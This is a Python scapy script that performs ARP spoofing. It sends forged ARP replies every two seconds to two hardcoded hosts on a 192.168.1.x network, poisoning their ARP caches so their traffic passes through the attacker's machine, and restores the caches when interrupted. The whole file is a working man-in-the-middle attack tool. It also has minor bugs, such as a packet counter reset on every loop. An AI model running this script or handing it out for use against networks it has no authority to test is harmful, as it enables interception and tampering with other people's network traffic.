#!/usr/bin/env python3
from pydoc import describe

import scapy.all as scapy
import time


#some updates for testing

def scan(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    answered = scapy.srp(arp_request_broadcast, timeout = 1, verbose=False)[0]

    return answered[0][1].hwsrc


def spoof(target_ip, spoof_ip):
    target_mac = scan(target_ip)
    packet = scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac , psrc=spoof_ip)
    scapy.send(packet, verbose=False)

def restore(destination_ip, source_ip):
    destination_mac = scan(destination_ip)
    source_mac = scan(source_ip)
    packets = scapy.ARP(op=2, pdst=destination_ip, hwdst=destination_mac, psrc=source_ip, hwsrc=source_mac)
    scapy.send(packets,count=4, verbose=False)

target_ip = "192.168.1.1"
gateway_ip = "192.168.1.8"
try:
    while True:
        sent_packets_count = 0
        spoof(target_ip, gateway_ip)
        spoof(gateway_ip, target_ip)
        sent_packets_count += 2 
        print("\rPackets Sent " + str(sent_packets_count), end="")
        time.sleep(2)
except KeyboardInterrupt:
    print("\nResetting Spoofer!")
    restore(target_ip, gateway_ip)
    restore(gateway_ip, target_ip)

